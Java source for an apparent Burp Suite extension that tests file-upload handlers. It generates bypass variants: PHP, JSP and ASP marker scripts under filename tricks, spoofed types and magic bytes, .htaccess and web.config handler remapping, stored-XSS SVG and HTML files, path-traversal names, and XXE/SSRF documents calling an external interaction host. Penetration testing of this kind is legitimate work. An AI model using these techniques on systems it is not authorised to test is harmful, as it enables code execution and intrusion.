package io.github.begdebekir.burp.uploadbreaker;

import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

/**
 * Pure logic for UploadBreaker: multipart parsing/rebuilding, bypass variant generation and result classification.
 * Bodies are handled as ISO-8859-1 strings so that every byte survives the round trip.
 */
public final class UploadLogic {
    private UploadLogic() {}

    public enum Kind { EXTENSION, CONTENT_TYPE, MAGIC_BYTES, CONFIG, CLIENT_SIDE, TRAVERSAL, OTHER_LANG }

    /** The file part of a multipart body. Offsets are into the body string. */
    public record FilePart(String boundary, int headersStart, int headersEnd, int contentStart, int contentEnd,
                           String fieldName, String filename, String contentType) {}

    /** One upload attempt. {@code expect} is the string that only appears when the server executed / rendered the file. */
    public record Variant(Kind kind, String label, String filename, String contentType, String content, String expect, boolean executable) {}

    private static final Pattern BOUNDARY = Pattern.compile("(?i)boundary=(?:\"([^\"]+)\"|([^;\\s]+))");
    private static final Pattern FILENAME = Pattern.compile("(?i)filename=\"([^\"]*)\"|filename=([^;\\r\\n]*)");
    private static final Pattern NAME = Pattern.compile("(?i);\\s*name=\"([^\"]*)\"");
    private static final Pattern CTYPE = Pattern.compile("(?im)^content-type:\\s*([^\\r\\n]*)");

    public static String boundary(String contentTypeHeader) {
        if (contentTypeHeader == null || !contentTypeHeader.toLowerCase(Locale.ROOT).contains("multipart/")) return null;
        Matcher m = BOUNDARY.matcher(contentTypeHeader);
        if (!m.find()) return null;
        return m.group(1) != null ? m.group(1) : m.group(2);
    }

    /** Finds the first part carrying a filename. Returns null if the body is not a multipart upload. */
    public static FilePart findFilePart(String contentTypeHeader, String body) {
        String b = boundary(contentTypeHeader);
        if (b == null || body == null) return null;
        String delim = "--" + b;
        int pos = body.indexOf(delim);
        while (pos >= 0) {
            int lineEnd = body.indexOf('\n', pos);
            if (lineEnd < 0) return null;
            if (body.startsWith(delim + "--", pos)) return null;
            int headersStart = lineEnd + 1;
            int sep = body.indexOf("\r\n\r\n", headersStart);
            int sepLen = 4;
            int lf = body.indexOf("\n\n", headersStart);
            if (sep < 0 || (lf >= 0 && lf < sep)) { sep = lf; sepLen = 2; }
            if (sep < 0) return null;
            int next = body.indexOf(delim, sep + sepLen);
            if (next < 0) return null;
            String headers = body.substring(headersStart, sep);
            Matcher fm = FILENAME.matcher(headers);
            if (fm.find()) {
                int contentEnd = next;
                if (contentEnd >= 2 && body.startsWith("\r\n", contentEnd - 2)) contentEnd -= 2;
                else if (contentEnd >= 1 && body.charAt(contentEnd - 1) == '\n') contentEnd -= 1;
                Matcher nm = NAME.matcher(headers);
                Matcher cm = CTYPE.matcher(headers);
                String fn = fm.group(1) != null ? fm.group(1) : fm.group(2).trim();
                return new FilePart(b, headersStart, sep, sep + sepLen, contentEnd,
                        nm.find() ? nm.group(1) : null, fn, cm.find() ? cm.group(1).trim() : null);
            }
            pos = next;
        }
        return null;
    }

    /** Rebuilds the body with a new filename, Content-Type (null removes the header) and content for the file part. */
    public static String rebuild(String body, FilePart p, String filename, String contentType, String content) {
        String headers = body.substring(p.headersStart(), p.headersEnd());
        String q = filename.replace("\"", "%22");
        Matcher fm = FILENAME.matcher(headers);
        if (fm.find()) headers = headers.substring(0, fm.start()) + "filename=\"" + q+ "\"" + headers.substring(fm.end());
        String nl = headers.contains("\r\n") || body.startsWith("\r\n", p.headersEnd()) ? "\r\n" : "\n";
        Matcher cm = CTYPE.matcher(headers);
        if (contentType != null) {
            if (cm.find()) headers = headers.substring(0, cm.start(1)) + contentType + headers.substring(cm.end(1));
            else headers = headers + nl + "Content-Type: " + contentType;
        } else if (cm.find()) {
            int lineStart = cm.start();
            int lineEnd = cm.end();
            if (lineStart >= nl.length() && headers.startsWith(nl, lineStart - nl.length())) lineStart -= nl.length();
            else if (headers.startsWith(nl, lineEnd)) lineEnd += nl.length();
            headers = headers.substring(0, lineStart) + headers.substring(lineEnd);
        }
        return body.substring(0, p.headersStart()) + headers + body.substring(p.headersEnd(), p.contentStart())
                + content + body.substring(p.contentEnd());
    }

    // ---------------------------------------------------------------- payloads

    /** Server-side markers: the source never contains the concatenated output string. */
    public static String phpMarker(String id) { return "<?php echo \"UB\".\"X" + id + "\"; ?>"; }
    public static String jspMarker(String id) { return "<%= \"UB\" + \"X" + id + "\" %>"; }
    public static String aspMarker(String id) { return "<%= \"UB\" & \"X" + id + "\" %>"; }
    public static String aspxMarker(String id) { return "<%@ Page Language=\"C#\" %><%= \"UB\" + \"X" + id + "\" %>"; }
    public static String expect(String id) { return "UBX" + id; }

    static final String GIF = "GIF89a;\n";
    static final String PNG = "\u0089PNG\r\n\u001a\n\u0000\u0000\u0000\rIHDR\u0000\u0000\u0000\u0001\u0000\u0000\u0000\u0001\b\u0006\u0000\u0000\u0000\u001f\u0015\u00c4\u0089\n";
    static final String JPEG = "\u00ff\u00d8\u00ff\u00e0\u0000\u0010JFIF\u0000\u0001\u0001\u0000\u0000\u0001\u0000\u0001\u0000\u0000\n";

    /** Families the user can toggle. */
    public static final Set<Kind> ALL = Set.of(Kind.values());

    /**
     * Generates the bypass variants. {@code token} must be unique per run; each variant gets its own id
     * ({@code token + two digits}) so results can be told apart.
     */
    public static List<Variant> variants(String originalFilename, String originalContentType, String token, Set<Kind> kinds) {
        List<Variant> out = new ArrayList<>();
        String imgType = originalContentType != null && originalContentType.toLowerCase(Locale.ROOT).startsWith("image/") ? originalContentType : "image/jpeg";
        String origExt = ext(originalFilename);
        if (origExt.isEmpty() || origExt.equals("php")) origExt = "jpg";
        int[] i = {0};
        java.util.function.Supplier<String> nextId = () -> token + String.format("%02d", i[0]++);

        if (kinds.contains(Kind.EXTENSION)) {
            String[] exts = {"php", "php3", "php4", "php5", "php7", "pht", "phtml", "phar", "phps", "pgif", "inc", "pHp", "PHP5", "Phtml"};
            for (String e : exts) out.add(php(Kind.EXTENSION, "extension ." + e, "ub_%s." + e, imgType, nextId.get(), ""));
            String o = origExt;
            String[][] tricks = {
                    {"double extension", "ub_%s.php." + o},
                    {"reverse double extension", "ub_%s." + o + ".php"},
                    {"trailing dot", "ub_%s.php."},
                    {"trailing space", "ub_%s.php "},
                    {"trailing slash", "ub_%s.php/"},
                    {"URL-encoded null byte", "ub_%s.php%00." + o},
                    {"raw null byte", "ub_%s.php\u0000." + o},
                    {"semicolon (IIS)", "ub_%s.php;." + o},
                    {"NTFS ADS ::$DATA", "ub_%s.php::$DATA"},
                    {"URL-encoded dot", "ub_%s%2Ephp"},
                    {"nested extension strip", "ub_%s.p.phphp"},
                    {"hash fragment", "ub_%s.php#." + o},
                    {"newline", "ub_%s.php\n." + o},
                    {"unicode dot", "ub_%s\u2024php"},
            };
            for (String[] t : tricks) out.add(php(Kind.EXTENSION, t[0], t[1], imgType, nextId.get(), ""));
        }
        if (kinds.contains(Kind.CONTENT_TYPE)) {
            String[] types = {"image/jpeg", "image/png", "image/gif", "application/octet-stream", "text/plain", "application/x-php", ""};
            for (String t : types)
                out.add(php(Kind.CONTENT_TYPE, "Content-Type: " + (t.isEmpty() ? "(empty)" : t), "ub_%s.php", t, nextId.get(), ""));
            Variant v = php(Kind.CONTENT_TYPE, "no Content-Type header + .php", "ub_%s.php", null, nextId.get(), "");
            out.add(v);
        }
        if (kinds.contains(Kind.MAGIC_BYTES)) {
            out.add(php(Kind.MAGIC_BYTES, "GIF89a header + .php", "ub_%s.php", "image/gif", nextId.get(), GIF));
            out.add(php(Kind.MAGIC_BYTES, "GIF89a header + .php.gif", "ub_%s.php.gif", "image/gif", nextId.get(), GIF));
            out.add(php(Kind.MAGIC_BYTES, "PNG header + .php", "ub_%s.php", "image/png", nextId.get(), PNG));
            out.add(php(Kind.MAGIC_BYTES, "JPEG header + .phtml", "ub_%s.phtml", "image/jpeg", nextId.get(), JPEG));
            out.add(php(Kind.MAGIC_BYTES, "GIF polyglot with image extension ." + origExt, "ub_%s." + origExt, imgType, nextId.get(), GIF));
        }
        if (kinds.contains(Kind.CONFIG)) {
            String id = nextId.get();
            out.add(new Variant(Kind.CONFIG, ".htaccess maps .ubx to PHP (upload, then the .ubx variant)", ".htaccess", "text/plain",
                    "AddType application/x-httpd-php .ubx\nAddHandler application/x-httpd-php .ubx\n", null, false));
            out.add(php(Kind.CONFIG, ".ubx file executed via .htaccess", "ub_%s.ubx", imgType, id, ""));
            out.add(new Variant(Kind.CONFIG, ".user.ini auto_prepend_file (PHP-FPM)", ".user.ini", "text/plain",
                    "auto_prepend_file=ub_" + id + ".ubx\n", null, false));
            String wid = nextId.get();
            out.add(new Variant(Kind.CONFIG, "web.config (IIS ASP execution)", "web.config", "text/xml",
                    "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<configuration><system.webServer><handlers accessPolicy=\"Read, Script, Write\">"
                            + "<add name=\"web_config\" path=\"*.config\" verb=\"*\" modules=\"IsapiModule\" scriptProcessor=\"%windir%\\system32\\inetsrv\\asp.dll\" resourceType=\"Unspecified\" requireAccess=\"Write\" preCondition=\"bitness64\"/>"
                            + "</handlers><security><requestFiltering><fileExtensions><remove fileExtension=\".config\"/></fileExtensions><hiddenSegments><remove segment=\"web.config\"/></hiddenSegments></requestFiltering></security></system.webServer></configuration>\n"
                            + "<!-- " + aspMarker(wid) + " -->\n", expect(wid), true));
        }
        if (kinds.contains(Kind.OTHER_LANG)) {
            String id;
            id = nextId.get(); out.add(new Variant(Kind.OTHER_LANG, "JSP", "ub_" + id + ".jsp", imgType, jspMarker(id), expect(id), true));
            id = nextId.get(); out.add(new Variant(Kind.OTHER_LANG, "JSPX-style .jspx", "ub_" + id + ".jspx", imgType,
                    "<jsp:root xmlns:jsp=\"http://java.sun.com/JSP/Page\" version=\"2.0\"><jsp:expression>\"UB\" + \"X" + id + "\"</jsp:expression></jsp:root>", expect(id), true));
            id = nextId.get(); out.add(new Variant(Kind.OTHER_LANG, "Classic ASP", "ub_" + id + ".asp", imgType, aspMarker(id), expect(id), true));
            id = nextId.get(); out.add(new Variant(Kind.OTHER_LANG, "ASP.NET .aspx", "ub_" + id + ".aspx", imgType, aspxMarker(id), expect(id), true));
            id = nextId.get(); out.add(new Variant(Kind.OTHER_LANG, "ASP.NET .ashx-style .cer", "ub_" + id + ".cer", imgType, aspMarker(id), expect(id), true));
        }
        if (kinds.contains(Kind.CLIENT_SIDE)) {
            String id;
            id = nextId.get(); out.add(new Variant(Kind.CLIENT_SIDE, "SVG with script (stored XSS)", "ub_" + id + ".svg", "image/svg+xml",
                    "<?xml version=\"1.0\" standalone=\"no\"?>\n<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"1\" height=\"1\"><script type=\"text/javascript\">/*UBX" + id + "*/alert(document.domain)</script></svg>",
                    "/*UBX" + id + "*/alert(document.domain)", false));
            id = nextId.get(); out.add(new Variant(Kind.CLIENT_SIDE, "HTML (stored XSS)", "ub_" + id + ".html", "text/html",
                    "<html><body><script>/*UBX" + id + "*/alert(document.domain)</script></body></html>", "/*UBX" + id + "*/alert(document.domain)", false));
            id = nextId.get(); out.add(new Variant(Kind.CLIENT_SIDE, "HTML disguised as image/png", "ub_" + id + ".htm", "image/png",
                    "<html><body><script>/*UBX" + id + "*/alert(document.domain)</script></body></html>", "/*UBX" + id + "*/alert(document.domain)", false));
            id = nextId.get(); out.add(new Variant(Kind.CLIENT_SIDE, "XML with XSLT/XHTML script", "ub_" + id + ".xml", "text/xml",
                    "<?xml version=\"1.0\"?><html xmlns=\"http://www.w3.org/1999/xhtml\"><script>/*UBX" + id + "*/alert(document.domain)</script></html>",
                    "/*UBX" + id + "*/alert(document.domain)", false));
            id = nextId.get(); out.add(new Variant(Kind.CLIENT_SIDE, FILENAME_XSS, "ub_" + id + "<img src=x onerror=alert('UBX" + id + "')>." + origExt, imgType,
                    "GIF89a;", "<img src=x onerror=alert('UBX" + id + "')>", false));
            id = nextId.get(); out.add(new Variant(Kind.CLIENT_SIDE, "SHTML server-side include", "ub_" + id + ".shtml", "text/html",
                    "<!--#echo var=\"DOCUMENT_NAME\" -->UB<!--#echo var=\"UNSET_UB\" -->X" + id, "UB(none)X" + id, true));
        }
        if (kinds.contains(Kind.TRAVERSAL)) {
            String[] names = {"../ub_%s.php", "..%2Fub_%s.php", "....//ub_%s.php", "..\\ub_%s.php", "/ub_%s.php"};
            for (String nm : names) out.add(php(Kind.TRAVERSAL, "path traversal " + nm.replace("ub_%s.php", "…"), nm, imgType, nextId.get(), ""));
        }
        return out;
    }

    /** Label of the variant whose file name carries HTML: it is reflected (not served) and checked in the upload response itself. */
    public static final String FILENAME_XSS = "XSS in file name";

    public static boolean isFilenameXss(Variant v) {
        return FILENAME_XSS.equals(v.label());
    }

    private static Variant php(Kind k, String label, String pattern, String ct, String id, String prefix) {
        return new Variant(k, label, pattern.replace("%s", id), ct, prefix + phpMarker(id) + "\n", expect(id), true);
    }

    public static String ext(String filename) {
        if (filename == null) return "";
        int dot = filename.lastIndexOf('.');
        return dot < 0 || dot == filename.length() - 1 ? "" : filename.substring(dot + 1).toLowerCase(Locale.ROOT);
    }

    /** The name the server most likely stored the file as (used to locate it). */
    public static String storedName(String filename) {
        String f = filename.replace("%00", "\u0000").replace("%2F", "/").replace("%2E", ".").replace("\\", "/");
        int nul = f.indexOf('\u0000');
        if (nul >= 0) f = f.substring(0, nul);
        int nl = f.indexOf('\n');
        if (nl >= 0) f = f.substring(0, nl);
        f = f.replace("::$DATA", "");
        int semi = f.indexOf(';');
        if (semi >= 0) f = f.substring(0, semi);
        int hash = f.indexOf('#');
        if (hash >= 0) f = f.substring(0, hash);
        int slash = f.lastIndexOf('/', f.length() - 2);
        if (slash >= 0) f = f.substring(slash + 1);
        while (f.endsWith(".") || f.endsWith(" ") || f.endsWith("/")) f = f.substring(0, f.length() - 1);
        return f;
    }

    // ---------------------------------------------------------------- classification

    private static final Pattern REJECT = Pattern.compile("(?i)not allowed|not permitted|invalid (file|extension|type|image)|unsupported|forbidden|disallowed|"
            + "only (images|jpe?g|png|gif)|file ?type|extension|rejected|blocked|malicious|virus|denied|error");

    public enum Outcome { ACCEPTED, REJECTED, UNCERTAIN }

    /**
     * Classifies the upload response against the baseline (the original, legitimate upload).
     * A 2xx response similar in shape to the baseline without new error wording counts as accepted.
     */
    public static Outcome classify(int baseStatus, String baseBody, int status, String body) {
        if (status <= 0) return Outcome.UNCERTAIN;
        if (status >= 400) return Outcome.REJECTED;
        boolean newError = body != null && REJECT.matcher(body).find() && (baseBody == null || !REJECT.matcher(baseBody).find());
        if (newError) return Outcome.REJECTED;
        if (status == baseStatus) return Outcome.ACCEPTED;
        if (status / 100 == baseStatus / 100) return Outcome.ACCEPTED;
        return Outcome.UNCERTAIN;
    }

    private static final Pattern URLISH = Pattern.compile("[\"'(=\\s>]([^\"'()<>\\s]{0,300}?)$");

    /** Finds URLs/paths in an upload response (or a page) that end with the stored filename. */
    public static List<String> locate(String body, String storedName) {
        Set<String> out = new LinkedHashSet<>();
        if (body == null || storedName == null || storedName.isEmpty()) return new ArrayList<>();
        String b = body.replace("\\/", "/");
        int from = 0;
        while (true) {
            int i = b.indexOf(storedName, from);
            if (i < 0) break;
            int start = Math.max(0, i - 300);
            Matcher m = URLISH.matcher(b.substring(start, i));
            String prefix = m.find() ? m.group(1) : "";
            String cand = prefix + storedName;
            if (cand.contains("/")) out.add(cand);
            from = i + storedName.length();
        }
        return new ArrayList<>(out);
    }

    /** Resolves a located path against the upload request URL. */
    public static String resolve(String requestUrl, String path) {
        if (path.startsWith("http://") || path.startsWith("https://")) return path;
        java.net.URI base = java.net.URI.create(requestUrl.replace(" ", "%20"));
        String origin = base.getScheme() + "://" + base.getRawAuthority();
        if (path.startsWith("//")) return base.getScheme() + ":" + path;
        if (path.startsWith("/")) return origin + path;
        String p = base.getRawPath() == null || base.getRawPath().isEmpty() ? "/" : base.getRawPath();
        return origin + p.substring(0, p.lastIndexOf('/') + 1) + path;
    }

    /** Applies a user template such as https://host/uploads/{filename}. */
    public static String fromTemplate(String template, String storedName) {
        if (template == null || template.isBlank() || !template.contains("{filename}")) return null;
        return template.trim().replace("{filename}", storedName.replace(" ", "%20"));
    }

    public enum Exec { EXECUTED, SERVED_RAW, NOT_FOUND }

    /** Interprets the retrieval of an uploaded file. */
    public static Exec execution(Variant v, int status, String body) {
        if (status < 200 || status >= 400 || body == null) return Exec.NOT_FOUND;
        if (v.expect() != null && body.contains(v.expect())) return Exec.EXECUTED;
        if (v.content() != null && v.content().length() > 8 && body.contains(v.content().trim().substring(Math.max(0, v.content().trim().length() - 40)))) return Exec.SERVED_RAW;
        return Exec.NOT_FOUND;
    }

    /** Whether a served file with this content type would be rendered as active content in a browser. */
    public static boolean rendersActive(String contentType) {
        if (contentType == null) return false;
        String c = contentType.toLowerCase(Locale.ROOT);
        return c.contains("text/html") || c.contains("image/svg") || c.contains("xhtml") || c.contains("text/xml") || c.contains("application/xml");
    }

    // -------------------------------------------------------------- out-of-band parser probes (XXE / SSRF)

    /**
     * A file that only causes an interaction when the server <b>parses</b> it: external entities (XXE) in SVG, XML and Office
     * documents, or an external image in an SVG that a renderer / thumbnailer fetches.
     *
     * @param xxe true for external-entity probes, false for plain external-resource fetches (SSRF)
     */
    public record OobVariant(String label, String filename, String contentType, String content, String host, boolean xxe) {}

    /** One probe per parser family; {@code hosts} supplies a fresh Collaborator host for each. */
    public static List<OobVariant> oobVariants(java.util.function.Supplier<String> hosts) {
        List<OobVariant> out = new ArrayList<>();
        String h = hosts.get();
        out.add(new OobVariant("SVG with external entity (XXE)", "ub_xxe.svg", "image/svg+xml",
                "<?xml version=\"1.0\" standalone=\"no\"?>\n<!DOCTYPE svg [<!ENTITY % ub SYSTEM \"http://" + h + "/svg.dtd\"> %ub;]>\n"
                        + "<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"10\" height=\"10\"><text x=\"0\" y=\"9\">ub</text></svg>", h, true));
        h = hosts.get();
        out.add(new OobVariant("SVG with external image (SSRF in image processing)", "ub_ssrf.svg", "image/svg+xml",
                "<?xml version=\"1.0\" standalone=\"no\"?>\n<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" width=\"10\" height=\"10\">"
                        + "<image xlink:href=\"http://" + h + "/img.png\" href=\"http://" + h + "/img.png\" width=\"10\" height=\"10\"/></svg>", h, false));
        h = hosts.get();
        out.add(new OobVariant("XML with external entity (XXE)", "ub_xxe.xml", "text/xml",
                "<?xml version=\"1.0\"?>\n<!DOCTYPE r [<!ENTITY % ub SYSTEM \"http://" + h + "/xml.dtd\"> %ub;]>\n<r>ub</r>", h, true));
        h = hosts.get();
        out.add(new OobVariant("DOCX with external entity (XXE)", "ub_xxe.docx", "application/vnd.openxmlformats-officedocument.wordprocessingml.document",
                office(h, "word/document.xml", "<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\"><w:body><w:p><w:r><w:t>ub</w:t></w:r></w:p></w:body></w:document>",
                        "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"), h, true));
        h = hosts.get();
        out.add(new OobVariant("XLSX with external entity (XXE)", "ub_xxe.xlsx", "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                office(h, "xl/workbook.xml", "<workbook xmlns=\"http://schemas.openxmlformats.org/spreadsheetml/2006/main\"><sheets/></workbook>",
                        "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"), h, true));
        return out;
    }

    /** A minimal Office Open XML package whose main part declares an external parameter entity; returned as ISO-8859-1 text. */
    static String office(String host, String mainPart, String mainXml, String mainType) {
        String dtd = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\n<!DOCTYPE ub [<!ENTITY % ub SYSTEM \"http://" + host + "/office.dtd\"> %ub;]>\n";
        java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
        try (java.util.zip.ZipOutputStream z = new java.util.zip.ZipOutputStream(bo)) {
            String types = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\n<Types xmlns=\"http://schemas.openxmlformats.org/package/2006/content-types\">"
                    + "<Default Extension=\"rels\" ContentType=\"application/vnd.openxmlformats-package.relationships+xml\"/><Default Extension=\"xml\" ContentType=\"application/xml\"/>"
                    + "<Override PartName=\"/" + mainPart + "\" ContentType=\"" + mainType + "\"/></Types>";
            String rels = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\n<Relationships xmlns=\"http://schemas.openxmlformats.org/package/2006/relationships\">"
                    + "<Relationship Id=\"rId1\" Type=\"http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument\" Target=\"" + mainPart + "\"/></Relationships>";
            entry(z, "[Content_Types].xml", dtd + types.substring(types.indexOf("<Types")));
            entry(z, "_rels/.rels", rels);
            entry(z, mainPart, dtd + mainXml);
        } catch (java.io.IOException e) {
            throw new IllegalStateException(e);
        }
        return new String(bo.toByteArray(), StandardCharsets.ISO_8859_1);
    }

    private static void entry(java.util.zip.ZipOutputStream z, String name, String text) throws java.io.IOException {
        z.putNextEntry(new java.util.zip.ZipEntry(name));
        z.write(text.getBytes(StandardCharsets.UTF_8));
        z.closeEntry();
    }
}
